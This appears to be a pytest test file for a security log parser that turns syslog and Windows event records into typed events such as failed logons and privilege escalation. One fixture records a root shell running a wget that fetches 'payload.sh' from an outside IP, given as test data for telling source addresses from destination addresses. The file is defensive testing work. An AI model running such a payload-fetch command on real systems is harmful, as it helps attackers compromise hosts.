"""
Tests 1–2 (plan checklist):
    1. Unit: Syslog parser — 50 real log lines, <1% field miss rate
    2. Unit: WinEvent parser — EventID 4625, 4688, 7045 → correct event_type
"""
import pytest
from log_parser.syslog import parse_line, parse_lines
from log_parser.winevent import parse_json_doc, EVENT_TYPE_MAP

# ─── Syslog sample lines (RFC3164 + RFC5424 mix) ────────────────────────────
SAMPLE_SYSLOG_LINES = [
    # RFC 5424
    "<34>1 2026-06-13T14:32:00Z webserver sshd 1234 - - Failed password for root from 203.0.113.45 port 22 ssh2",
    "<34>1 2026-06-13T14:32:01Z webserver sshd 1234 - - Failed password for admin from 203.0.113.45 port 22 ssh2",
    "<86>1 2026-06-13T14:33:00Z dc01 Microsoft-Windows-Security-Auditing 9876 - - An account failed to log on.",
    # RFC 3164
    "<34>Jun 13 14:32:05 fw01 sshd[5678]: Failed password for invalid user test from 198.51.100.9 port 4444 ssh2",
    "<34>Jun 13 14:32:06 fw01 sshd[5678]: Accepted password for deploy from 10.0.0.5 port 22 ssh2",
    "<165>Jun 13 14:35:00 router kernel: Connection refused from 203.0.113.1 port 8080",
]

# Generate 50 lines (repeat + variants)
FIFTY_LINES = (SAMPLE_SYSLOG_LINES * 9)[:50]


class TestSyslogParser:
    def test_parse_50_lines_low_miss_rate(self):
        events = parse_lines(FIFTY_LINES)
        parsed = len(events)
        total  = len(FIFTY_LINES)
        miss_rate = (total - parsed) / total
        assert miss_rate < 0.01, f"Miss rate {miss_rate:.2%} exceeds 1% threshold"

    def test_rfc5424_fields_extracted(self):
        line = "<34>1 2026-06-13T14:32:00Z webserver sshd 1234 - - Failed password for root from 203.0.113.45 port 22"
        ev = parse_line(line)
        assert ev is not None
        assert ev.host == "webserver"
        assert ev.source_format == "syslog"
        assert ev.timestamp is not None

    def test_rfc3164_fields_extracted(self):
        line = "<34>Jun 13 14:32:05 fw01 sshd[5678]: Failed password for root from 198.51.100.9 port 22 ssh2"
        ev = parse_line(line)
        assert ev is not None
        assert ev.host == "fw01"

    def test_plain_rfc3164_without_pri_fields_extracted(self):
        line = "Jun 13 14:32:05 fw01 sshd[5678]: Failed password for root from 198.51.100.9 port 22 ssh2"
        ev = parse_line(line)
        assert ev is not None
        assert ev.host == "fw01"
        assert ev.source_ip == "198.51.100.9"
        assert ev.event_type == "failed_logon"

    def test_failed_password_event_type(self):
        line = "<34>1 2026-06-13T14:32:00Z host sshd 1 - - Failed password for root from 1.2.3.4 port 22"
        ev = parse_line(line)
        assert ev is not None
        assert ev.event_type == "failed_logon"

    def test_ip_extraction(self):
        line = "<34>Jun 13 14:32:05 fw01 sshd: Failed password from 203.0.113.45 port 22"
        ev = parse_line(line)
        assert ev is not None
        assert ev.source_ip == "203.0.113.45"

    def test_empty_line_returns_none(self):
        assert parse_line("") is None
        assert parse_line("   ") is None


# ─── Windows Event Log ───────────────────────────────────────────────────────
def _make_winevent(event_id: int, src_ip: str = "192.168.1.5") -> dict:
    return {
        "@timestamp": "2026-06-13T14:32:00Z",
        "host": {"hostname": "dc01"},
        "winlog": {
            "event_id": str(event_id),
            "computer_name": "dc01",
            "event_data": {
                "TargetUserName": "jdoe",
                "IpAddress": src_ip,
            },
        },
    }


class TestWinEventParser:
    def test_eventid_4625_failed_logon(self):
        ev = parse_json_doc(_make_winevent(4625))
        assert ev is not None
        assert ev.event_type == "failed_logon"

    def test_eventid_4688_process_create(self):
        ev = parse_json_doc(_make_winevent(4688))
        assert ev is not None
        assert ev.event_type == "process_create"

    def test_eventid_7045_service_installed(self):
        ev = parse_json_doc(_make_winevent(7045))
        assert ev is not None
        assert ev.event_type == "service_installed"

    def test_user_extracted(self):
        ev = parse_json_doc(_make_winevent(4625))
        assert ev is not None
        assert ev.user == "jdoe"

    def test_source_format(self):
        ev = parse_json_doc(_make_winevent(4624))
        assert ev is not None
        assert ev.source_format == "winevent"

    def test_high_severity_for_4625(self):
        ev = parse_json_doc(_make_winevent(4625))
        assert ev is not None
        assert ev.severity == "high"

    def test_critical_severity_for_4720(self):
        ev = parse_json_doc(_make_winevent(4720))
        assert ev is not None
        assert ev.severity == "critical"


def test_sudo_root_session_is_privilege_escalation_not_ssh_login():
    ev = parse_line(
        "Jun 14 02:10:21 webserver sudo[3121]: "
        "pam_unix(sudo:session): session opened for user root by ubuntu(uid=1000)"
    )
    assert ev is not None
    assert ev.event_type == "privilege_escalation"


def test_outbound_wget_ip_is_destination_not_source():
    ev = parse_line(
        "Jun 14 02:10:35 webserver bash[3130]: root: "
        "wget http://203.0.113.45/payload.sh -O /tmp/payload.sh"
    )
    assert ev is not None
    assert ev.source_ip is None
    assert ev.dest_ip == "203.0.113.45"


def test_firewall_src_and_dst_are_distinguished():
    ev = parse_line(
        "Jun 14 06:00:01 corp-gw firewall[10001]: "
        "BLOCK SRC=198.51.100.40 DST=10.0.0.1 PROTO=TCP DPT=22 SYN"
    )
    assert ev is not None
    assert ev.source_ip == "198.51.100.40"
    assert ev.dest_ip == "10.0.0.1"
